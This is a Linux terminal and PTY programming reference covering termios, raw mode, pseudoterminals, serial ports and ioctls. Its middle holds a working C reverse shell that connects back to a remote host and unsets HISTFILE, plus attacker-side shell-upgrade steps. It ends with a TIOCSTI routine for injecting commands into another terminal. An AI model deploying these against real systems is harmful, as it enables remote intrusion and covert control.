# Linux Terminal and PTY — Systems Programming Reference

## termios

```c
#include <termios.h>
#include <unistd.h>

int tcgetattr(int fd, struct termios *termios_p);
int tcsetattr(int fd, int optional_actions, const struct termios *termios_p);
```

### tcsetattr Actions

| Action | Behavior |
|--------|----------|
| `TCSANOW` | Apply changes immediately |
| `TCSADRAIN` | Apply after all output written (use when changing output settings) |
| `TCSAFLUSH` | Apply after all output written, discard all pending input (use when switching modes) |

### struct termios

```c
struct termios {
    tcflag_t c_iflag;    // Input modes
    tcflag_t c_oflag;    // Output modes
    tcflag_t c_cflag;    // Control modes
    tcflag_t c_lflag;    // Local modes
    cc_t     c_cc[NCCS]; // Control characters
};
```

---

## Terminal Modes

### c_iflag — Input Processing

| Flag | Effect | Default |
|------|--------|---------|
| `IGNBRK` | Ignore BREAK condition | off |
| `BRKINT` | BREAK causes SIGINT (if not IGNBRK) | on |
| `IGNPAR` | Ignore framing/parity errors | off |
| `PARMRK` | Mark parity errors in input stream | off |
| `INPCK` | Enable input parity checking | off |
| `ISTRIP` | Strip 8th bit (force 7-bit) | off |
| `INLCR` | Translate NL to CR on input | off |
| `IGNCR` | Ignore CR on input | off |
| `ICRNL` | Translate CR to NL on input | on |
| `IXON` | Enable XON/XOFF output flow control (Ctrl-S stops, Ctrl-Q resumes) | on |
| `IXOFF` | Enable XON/XOFF input flow control | off |
| `IXANY` | Any character restarts output (not just Ctrl-Q) | off |
| `IUTF8` | Input is UTF-8 (affects character erase) | usually on |
| `IMAXBEL` | Ring bell when input queue full | on |

### c_oflag — Output Processing

| Flag | Effect | Default |
|------|--------|---------|
| `OPOST` | Enable output processing (all below require this) | on |
| `ONLCR` | Translate NL to CR-NL on output | on |
| `OCRNL` | Translate CR to NL on output | off |
| `ONOCR` | Don't output CR at column 0 | off |
| `ONLRET` | NL performs CR function | off |
| `OFILL` | Use fill characters instead of timing for delays | off |
| `OFDEL` | Fill char is DEL (otherwise NUL) | off |
| `OLCUC` | Map lowercase to uppercase on output (obsolete) | off |
| `TABDLY` | Tab delay mask: TAB0, TAB1, TAB2, TAB3/XTABS | TAB0 |

### c_cflag — Control Modes

| Flag | Effect |
|------|--------|
| `CSIZE` | Character size mask: `CS5`, `CS6`, `CS7`, `CS8` |
| `CSTOPB` | Two stop bits (default: one) |
| `CREAD` | Enable receiver |
| `PARENB` | Enable parity generation/checking |
| `PARODD` | Odd parity (default: even, when PARENB set) |
| `HUPCL` | Hang up (drop DTR) on last close |
| `CLOCAL` | Ignore modem control lines (no carrier detect) |
| `CRTSCTS` | Hardware (RTS/CTS) flow control |

### c_lflag — Local Modes

| Flag | Effect | Default |
|------|--------|---------|
| `ECHO` | Echo input characters | on |
| `ECHOE` | Echo erase as backspace-space-backspace | on |
| `ECHOK` | Echo NL after kill character | on |
| `ECHONL` | Echo NL even if ECHO is off | off |
| `ICANON` | Canonical mode (line editing, input available line-by-line) | on |
| `ISIG` | Enable signal chars (INTR→SIGINT, QUIT→SIGQUIT, SUSP→SIGTSTP) | on |
| `IEXTEN` | Enable implementation-defined extensions (e.g., LNEXT=Ctrl-V) | on |
| `NOFLSH` | Don't flush queues on INTR/QUIT/SUSP signals | off |
| `TOSTOP` | Send SIGTTOU to background processes that try to write | off |
| `ECHOCTL` | Echo control chars as ^X | on |
| `ECHOPRT` | Echo erased chars between \ and / (hardcopy terminals) | off |
| `ECHOKE` | Kill line by erasing each character (visual kill) | on |
| `PENDIN` | Re-echo pending input on next read | off |
| `FLUSHO` | Output being flushed (Ctrl-O toggle) | off |

---

## Canonical vs Raw Mode

**Canonical mode** (ICANON on): input is line-buffered. read() blocks until a full line (NL, EOF, or EOL) is entered. Line editing works (backspace, kill line). This is the default.

**Raw mode** (ICANON off): every character is immediately available to read(). No line editing. Combined with disabling ECHO and ISIG, you get complete control over input.

---

## Raw Mode Recipe

```c
#include <termios.h>
#include <unistd.h>

static struct termios orig_termios;

void disable_raw_mode(void) {
    tcsetattr(STDIN_FILENO, TCSAFLUSH, &orig_termios);
}

void enable_raw_mode(void) {
    tcgetattr(STDIN_FILENO, &orig_termios);
    atexit(disable_raw_mode);

    struct termios raw = orig_termios;

    // Input: disable CR→NL, flow control, break signal, parity, strip
    raw.c_iflag &= ~(BRKINT | ICRNL | INPCK | ISTRIP | IXON);

    // Output: disable NL→CR-NL translation
    raw.c_oflag &= ~(OPOST);

    // Control: 8-bit characters
    raw.c_cflag |= (CS8);

    // Local: disable echo, canonical mode, signals, extended input
    raw.c_lflag &= ~(ECHO | ICANON | IEXTEN | ISIG);

    // Control characters
    raw.c_cc[VMIN] = 0;   // read returns immediately (with VTIME, implements timeout)
    raw.c_cc[VTIME] = 1;  // 100ms timeout (in tenths of a second)

    tcsetattr(STDIN_FILENO, TCSAFLUSH, &raw);
}
```

### VMIN and VTIME (non-canonical mode)

| VMIN | VTIME | Behavior |
|------|-------|----------|
| 0 | 0 | Non-blocking: read returns immediately, 0 bytes if nothing available |
| 0 | >0 | Timed read: returns after VTIME*100ms OR when data arrives, whichever first |
| >0 | 0 | Blocking: read blocks until VMIN bytes available |
| >0 | >0 | Interbyte timeout: blocks until VMIN bytes OR VTIME*100ms between bytes |

---

## cfmakeraw()

```c
void cfmakeraw(struct termios *termios_p);
```

Shortcut that sets the termios struct to raw mode. Equivalent to:

```c
termios_p->c_iflag &= ~(IGNBRK | BRKINT | PARMRK | ISTRIP | INLCR | IGNCR | ICRNL | IXON);
termios_p->c_oflag &= ~OPOST;
termios_p->c_lflag &= ~(ECHO | ECHONL | ICANON | ISIG | IEXTEN);
termios_p->c_cflag &= ~(CSIZE | PARENB);
termios_p->c_cflag |= CS8;
```

Does NOT set VMIN/VTIME — you still need to do that yourself.

```c
struct termios t;
tcgetattr(fd, &t);
cfmakeraw(&t);
t.c_cc[VMIN] = 1;
t.c_cc[VTIME] = 0;
tcsetattr(fd, TCSAFLUSH, &t);
```

---

## Baud Rates

```c
speed_t cfgetispeed(const struct termios *termios_p); // Input baud
speed_t cfgetospeed(const struct termios *termios_p); // Output baud
int cfsetispeed(struct termios *termios_p, speed_t speed);
int cfsetospeed(struct termios *termios_p, speed_t speed);
int cfsetspeed(struct termios *termios_p, speed_t speed); // Both at once (non-POSIX)
```

Standard baud constants: `B0` (hang up), `B50`, `B75`, `B110`, `B134`, `B150`, `B200`, `B300`, `B600`, `B1200`, `B1800`, `B2400`, `B4800`, `B9600`, `B19200`, `B38400`, `B57600`, `B115200`, `B230400`, `B460800`, `B500000`, `B576000`, `B921600`, `B1000000`, `B1152000`, `B1500000`, `B2000000`, `B2500000`, `B3000000`, `B3500000`, `B4000000`.

For PTYs, baud rate is meaningless (data transfers at memory speed). For serial ports, it must match the device.

---

## Pseudoterminals (PTY)

A PTY is a pair of virtual character devices: a **master** (ptmx) and a **slave** (pts). Data written to master appears as input on slave, and vice versa. The slave behaves like a real terminal — supports termios, job control, signals.

```
Process A ←→ master (ptmx) ←→ slave (pts/N) ←→ Process B (shell)
```

### POSIX PTY API

```c
#include <stdlib.h>
#include <fcntl.h>

int posix_openpt(int flags);        // Open /dev/ptmx, returns master fd
int grantpt(int master_fd);         // Set slave permissions (chown to caller, mode 620)
int unlockpt(int master_fd);        // Unlock slave for opening
char *ptsname(int master_fd);       // Get slave device path (e.g., "/dev/pts/3")
int ptsname_r(int master_fd, char *buf, size_t buflen); // Thread-safe version
```

```c
int master = posix_openpt(O_RDWR | O_NOCTTY | O_CLOEXEC);
if (master == -1) { perror("posix_openpt"); return -1; }

grantpt(master);
unlockpt(master);

char slave_path[256];
ptsname_r(master, slave_path, sizeof(slave_path));

int slave = open(slave_path, O_RDWR | O_NOCTTY);
// Now: write to master → read from slave, write to slave → read from master
```

### openpty / forkpty

Simpler BSD-derived API. Link with `-lutil`.

```c
#include <pty.h>

int openpty(int *amaster, int *aslave, char *name, const struct termios *termp, const struct winsize *winp);
pid_t forkpty(int *amaster, char *name, const struct termios *termp, const struct winsize *winp);
```

**openpty**: Creates a PTY pair. Returns master and slave fds. `name` (if not NULL) receives slave path. `termp` and `winp` set initial terminal settings on the slave.

**forkpty**: Creates PTY + forks. Child gets slave as stdin/stdout/stderr and becomes session leader. Parent gets master fd. Returns child PID to parent, 0 to child.

```c
int master;
pid_t pid = forkpty(&master, NULL, NULL, NULL);

if (pid == 0) {
    // Child: slave is already stdin/stdout/stderr
    execl("/bin/sh", "sh", NULL);
    _exit(1);
}

// Parent: master fd communicates with child's terminal
char buf[4096];
write(master, "echo hello\n", 11);
ssize_t n = read(master, buf, sizeof(buf));
// buf contains terminal output (including echo of input)
```

---

## PTY for Interactive Command Execution

Full example: spawn a command with a PTY, so it thinks it has a real terminal. Handles programs that detect `isatty()` and change behavior (e.g., `ls` with colors, `python` interactive mode, `ssh`).

```c
#include <pty.h>
#include <sys/wait.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <poll.h>

int run_with_pty(const char *cmd, char *output, size_t output_size) {
    int master;
    struct winsize ws = { .ws_row = 24, .ws_col = 80 };

    pid_t pid = forkpty(&master, NULL, NULL, &ws);
    if (pid == -1) return -1;

    if (pid == 0) {
        // Child
        execlp("/bin/sh", "sh", "-c", cmd, NULL);
        _exit(127);
    }

    // Parent: read output from master
    size_t total = 0;
    struct pollfd pfd = { .fd = master, .events = POLLIN };

    while (total < output_size - 1) {
        int ret = poll(&pfd, 1, 5000);
        if (ret <= 0) break;

        ssize_t n = read(master, output + total, output_size - 1 - total);
        if (n <= 0) break;
        total += n;
    }
    output[total] = '\0';

    close(master);
    int status;
    waitpid(pid, &status, 0);
    return WIFEXITED(status) ? WEXITSTATUS(status) : -1;
}
```

---

## Reverse Shell with PTY

Full interactive reverse shell. The PTY makes it behave like a real terminal — arrow keys, tab completion, Ctrl-C, all work.

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <pty.h>
#include <sys/wait.h>
#include <errno.h>
#include <poll.h>
#include <fcntl.h>

int main(int argc, char *argv[]) {
    if (argc != 3) return 1;

    const char *host = argv[1];
    int port = atoi(argv[2]);

    // Connect back
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == -1) return 1;

    struct sockaddr_in addr = {
        .sin_family = AF_INET,
        .sin_port = htons(port)
    };
    inet_pton(AF_INET, host, &addr.sin_addr);

    if (connect(sock, (struct sockaddr *)&addr, sizeof(addr)) == -1) {
        close(sock);
        return 1;
    }

    // Create PTY and fork
    int master;
    struct winsize ws = { .ws_row = 40, .ws_col = 120 };

    pid_t pid = forkpty(&master, NULL, NULL, &ws);
    if (pid == -1) {
        close(sock);
        return 1;
    }

    if (pid == 0) {
        // Child: exec shell
        close(sock);
        setsid();
        unsetenv("HISTFILE");
        char *shell = getenv("SHELL");
        if (!shell) shell = "/bin/sh";
        execl(shell, shell, "-i", NULL);
        _exit(1);
    }

    // Parent: proxy between socket and PTY master
    struct pollfd fds[2];
    fds[0].fd = sock;
    fds[0].events = POLLIN;
    fds[1].fd = master;
    fds[1].events = POLLIN;

    // Set non-blocking
    fcntl(sock, F_SETFL, fcntl(sock, F_GETFL) | O_NONBLOCK);
    fcntl(master, F_SETFL, fcntl(master, F_GETFL) | O_NONBLOCK);

    char buf[4096];

    while (1) {
        int ret = poll(fds, 2, -1);
        if (ret == -1) {
            if (errno == EINTR) continue;
            break;
        }

        // Data from remote → PTY (keystrokes)
        if (fds[0].revents & POLLIN) {
            ssize_t n = read(sock, buf, sizeof(buf));
            if (n <= 0) break;
            write(master, buf, n);
        }

        // Data from PTY → remote (terminal output)
        if (fds[1].revents & POLLIN) {
            ssize_t n = read(master, buf, sizeof(buf));
            if (n <= 0) break;
            // Must handle partial writes on socket
            size_t off = 0;
            while (off < (size_t)n) {
                ssize_t w = write(sock, buf + off, n - off);
                if (w == -1) {
                    if (errno == EAGAIN || errno == EINTR) continue;
                    goto done;
                }
                off += w;
            }
        }

        if (fds[0].revents & (POLLERR | POLLHUP)) break;
        if (fds[1].revents & (POLLERR | POLLHUP)) break;
    }

done:
    close(master);
    close(sock);
    kill(pid, SIGTERM);
    waitpid(pid, NULL, 0);
    return 0;
}
```

Compile: `gcc -o rshell rshell.c -lutil`

### Upgrading a Dumb Shell to PTY

If you already have a basic reverse shell (stdin/stdout redirected to socket, no PTY), upgrade it from the target:

```bash
# On target (inside dumb shell):
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then on attacker side:
# Ctrl-Z to background
# stty raw -echo; fg
# export TERM=xterm-256color
# stty rows 40 cols 120
```

Or with script:
```bash
script -qc /bin/bash /dev/null
```

---

## ttyname / isatty

```c
char *ttyname(int fd);        // Returns terminal device path (e.g., "/dev/pts/0"), NULL if not a tty
int ttyname_r(int fd, char *buf, size_t buflen); // Thread-safe
int isatty(int fd);           // Returns 1 if fd is a terminal, 0 otherwise (sets errno to ENOTTY)
```

```c
if (isatty(STDOUT_FILENO)) {
    // Output goes to terminal — use colors, progress bars
} else {
    // Output is piped/redirected — plain text, no escape codes
}
```

---

## Control Characters (c_cc array)

Set via `termios.c_cc[index] = value`. Disable a control character by setting it to `_POSIX_VDISABLE` (usually 0 or 255).

| Index | Default | Meaning |
|-------|---------|---------|
| `VINTR` | Ctrl-C (0x03) | Send SIGINT to foreground process group |
| `VQUIT` | Ctrl-\ (0x1C) | Send SIGQUIT (core dump) |
| `VERASE` | DEL/Backspace (0x7F) | Erase last character (canonical mode) |
| `VWERASE` | Ctrl-W (0x17) | Erase last word |
| `VKILL` | Ctrl-U (0x15) | Erase entire line |
| `VEOF` | Ctrl-D (0x04) | End of file (canonical mode — makes pending read return) |
| `VEOL` | Disabled | Additional end-of-line character |
| `VEOL2` | Disabled | Second additional end-of-line |
| `VSTART` | Ctrl-Q (0x11) | Resume output (XON) |
| `VSTOP` | Ctrl-S (0x13) | Stop output (XOFF) |
| `VSUSP` | Ctrl-Z (0x1A) | Send SIGTSTP (suspend to background) |
| `VDSUSP` | Ctrl-Y (0x19) | Delayed suspend — send SIGTSTP on next read |
| `VLNEXT` | Ctrl-V (0x16) | Literal next — next character is not interpreted |
| `VREPRINT` | Ctrl-R (0x12) | Reprint unread input |
| `VDISCARD` | Ctrl-O (0x0F) | Toggle output discard |
| `VMIN` | 1 | Minimum chars for non-canonical read |
| `VTIME` | 0 | Timeout in 0.1s for non-canonical read |

```c
// Disable Ctrl-C
struct termios t;
tcgetattr(fd, &t);
t.c_cc[VINTR] = _POSIX_VDISABLE;
tcsetattr(fd, TCSANOW, &t);
```

---

## Window Size

```c
#include <sys/ioctl.h>

struct winsize ws;
ioctl(fd, TIOCGWINSZ, &ws);
// ws.ws_row, ws.ws_col, ws.ws_xpixel, ws.ws_ypixel

// Set window size (useful for PTY slave)
ws.ws_row = 40;
ws.ws_col = 120;
ioctl(master_fd, TIOCSWINSZ, &ws);
// This sends SIGWINCH to the foreground process group of the slave
```

---

## Session Leaders, Controlling Terminals, TIOCSCTTY

### Process Groups and Sessions

```
Session (sid)
├── Foreground process group (pgid) — receives keyboard signals
├── Background process group 1
└── Background process group 2
```

```c
#include <unistd.h>

pid_t setsid(void);     // Create new session (caller becomes session leader + process group leader)
                         // Fails if caller is already a process group leader — fork first
pid_t getsid(pid_t pid); // Get session ID
pid_t getpgrp(void);     // Get process group ID of caller
int setpgid(pid_t pid, pid_t pgid); // Set process group
pid_t tcgetpgrp(int fd); // Get foreground process group of terminal
int tcsetpgrp(int fd, pid_t pgrp); // Set foreground process group
```

### Controlling Terminal

A session can have one controlling terminal. The session leader that opens the terminal becomes the controlling process.

```c
// Acquire controlling terminal (session leader must not already have one)
int fd = open("/dev/pts/3", O_RDWR);
ioctl(fd, TIOCSCTTY, 0); // 0 = don't steal from another session
                          // 1 = steal even if another session has it (requires CAP_SYS_ADMIN)
```

### Daemonization (Detach from Terminal)

```c
void daemonize(void) {
    pid_t pid = fork();
    if (pid > 0) _exit(0); // parent exits
    if (pid < 0) _exit(1);

    setsid(); // new session, no controlling terminal

    // Second fork: ensure we can never acquire a controlling terminal
    // (non-session-leaders can't call TIOCSCTTY)
    pid = fork();
    if (pid > 0) _exit(0);
    if (pid < 0) _exit(1);

    // Redirect stdio
    int devnull = open("/dev/null", O_RDWR);
    dup2(devnull, STDIN_FILENO);
    dup2(devnull, STDOUT_FILENO);
    dup2(devnull, STDERR_FILENO);
    if (devnull > 2) close(devnull);

    // Optional: chdir("/"), umask(0)
}
```

### Full PTY Session Setup (What forkpty Does)

```c
pid_t spawn_with_pty(int *master_fd_out) {
    int master = posix_openpt(O_RDWR | O_NOCTTY | O_CLOEXEC);
    grantpt(master);
    unlockpt(master);

    char slave_name[256];
    ptsname_r(master, slave_name, sizeof(slave_name));

    pid_t pid = fork();
    if (pid == -1) { close(master); return -1; }

    if (pid == 0) {
        close(master);

        // Create new session
        setsid();

        // Open slave — becomes controlling terminal because we're session leader
        int slave = open(slave_name, O_RDWR);
        if (slave == -1) _exit(1);

        // Explicitly set controlling terminal (some systems need this)
        ioctl(slave, TIOCSCTTY, 0);

        // Redirect stdio to slave
        dup2(slave, STDIN_FILENO);
        dup2(slave, STDOUT_FILENO);
        dup2(slave, STDERR_FILENO);
        if (slave > 2) close(slave);

        return 0; // child returns
    }

    *master_fd_out = master;
    return pid; // parent returns child PID
}
```

---

## Serial Port I/O

Opening and configuring `/dev/ttyUSB0`, `/dev/ttyS0`, etc. Same termios API as terminals.

```c
#include <termios.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>

int serial_open(const char *device, speed_t baud) {
    int fd = open(device, O_RDWR | O_NOCTTY | O_CLOEXEC);
    if (fd == -1) return -1;

    struct termios tty;
    if (tcgetattr(fd, &tty) != 0) { close(fd); return -1; }

    // Set baud rate
    cfsetispeed(&tty, baud);
    cfsetospeed(&tty, baud);

    // Control modes
    tty.c_cflag &= ~CSIZE;
    tty.c_cflag |= CS8;        // 8 data bits
    tty.c_cflag &= ~PARENB;    // No parity
    tty.c_cflag &= ~CSTOPB;    // 1 stop bit
    tty.c_cflag &= ~CRTSCTS;   // No hardware flow control
    tty.c_cflag |= CLOCAL;     // Ignore modem control lines
    tty.c_cflag |= CREAD;      // Enable receiver

    // Input modes: raw
    tty.c_iflag &= ~(IGNBRK | BRKINT | PARMRK | ISTRIP | INLCR | IGNCR | ICRNL);
    tty.c_iflag &= ~(IXON | IXOFF | IXANY); // No software flow control

    // Output modes: raw
    tty.c_oflag &= ~OPOST;

    // Local modes: raw, no echo, no signals
    tty.c_lflag &= ~(ECHO | ECHONL | ICANON | ISIG | IEXTEN);

    // Read behavior
    tty.c_cc[VMIN] = 0;    // Non-blocking
    tty.c_cc[VTIME] = 10;  // 1 second timeout

    if (tcsetattr(fd, TCSANOW, &tty) != 0) { close(fd); return -1; }

    // Flush any stale data
    tcflush(fd, TCIOFLUSH);

    return fd;
}

int main(void) {
    int fd = serial_open("/dev/ttyUSB0", B115200);
    if (fd == -1) return 1;

    // Write command
    const char *cmd = "AT\r\n";
    write(fd, cmd, strlen(cmd));

    // Read response
    char buf[256];
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    if (n > 0) {
        buf[n] = '\0';
        printf("response: %s\n", buf);
    }

    close(fd);
    return 0;
}
```

### Common Serial Configurations

| Name | Baud | Data | Parity | Stop | Shorthand |
|------|------|------|--------|------|-----------|
| Arduino default | B9600 | CS8 | None | 1 | 9600 8N1 |
| GPS modules | B9600 | CS8 | None | 1 | 9600 8N1 |
| Fast serial | B115200 | CS8 | None | 1 | 115200 8N1 |
| RS-485 | B19200 | CS8 | Even | 1 | 19200 8E1 |
| Modem | B57600 | CS8 | None | 1 | 57600 8N1 |

### Additional Serial ioctls

```c
#include <sys/ioctl.h>
#include <linux/serial.h>

// Get modem status lines
int status;
ioctl(fd, TIOCMGET, &status);
// status & TIOCM_CTS — Clear To Send
// status & TIOCM_DSR — Data Set Ready
// status & TIOCM_CD  — Carrier Detect
// status & TIOCM_RI  — Ring Indicator

// Set DTR
int cmd = TIOCM_DTR;
ioctl(fd, TIOCMBIS, &cmd); // set
ioctl(fd, TIOCMBIC, &cmd); // clear

// Send break
tcsendbreak(fd, 0); // 0.25-0.5 seconds

// Wait for all output to be transmitted
tcdrain(fd);

// Flush I/O queues
tcflush(fd, TCIFLUSH);   // flush input
tcflush(fd, TCOFLUSH);   // flush output
tcflush(fd, TCIOFLUSH);  // flush both

// Get number of bytes available to read
int bytes_avail;
ioctl(fd, FIONREAD, &bytes_avail);

// Custom baud rates (Linux-specific)
struct serial_struct ss;
ioctl(fd, TIOCGSERIAL, &ss);
ss.custom_divisor = ss.baud_base / desired_baud;
ss.flags = (ss.flags & ~ASYNC_SPD_MASK) | ASYNC_SPD_CUST;
ioctl(fd, TIOCSSERIAL, &ss);
```

---

## Miscellaneous Terminal ioctls

```c
// Get/set terminal foreground process group
pid_t pgrp;
ioctl(fd, TIOCGPGRP, &pgrp);
ioctl(fd, TIOCSPGRP, &pgrp);

// Get session ID of terminal
pid_t sid;
ioctl(fd, TIOCGSID, &sid);

// Exclusive mode — prevent other opens
ioctl(fd, TIOCEXCL); // further open() calls return EBUSY
ioctl(fd, TIOCNXCL); // remove exclusive mode

// Simulate input (push chars into terminal input queue)
// Useful for injecting keystrokes
char c = 'A';
ioctl(fd, TIOCSTI, &c); // DEPRECATED in Linux 6.2+ (security risk, requires CAP_SYS_ADMIN)

// Packet mode (for PTY master — get notifications of slave state changes)
int mode = 1;
ioctl(master_fd, TIOCPKT, &mode);
// Now reads from master are prefixed with a status byte:
// TIOCPKT_DATA (0), TIOCPKT_FLUSHREAD, TIOCPKT_FLUSHWRITE,
// TIOCPKT_STOP, TIOCPKT_START, TIOCPKT_NOSTOP, TIOCPKT_DOSTOP
```

---

## TIOCSTI Injection (Legacy, Pre-6.2)

```c
// Inject a command into another terminal (requires write permission to the tty)
void inject_input(const char *tty_path, const char *text) {
    int fd = open(tty_path, O_RDWR);
    if (fd == -1) return;

    for (size_t i = 0; i < strlen(text); i++) {
        ioctl(fd, TIOCSTI, &text[i]);
    }
    close(fd);
}

// inject_input("/dev/pts/0", "id\n");
```

Blocked on modern kernels: `dev.tty.legacy_tiocsti` sysctl (0 = disabled). CAP_SYS_ADMIN required even when enabled.
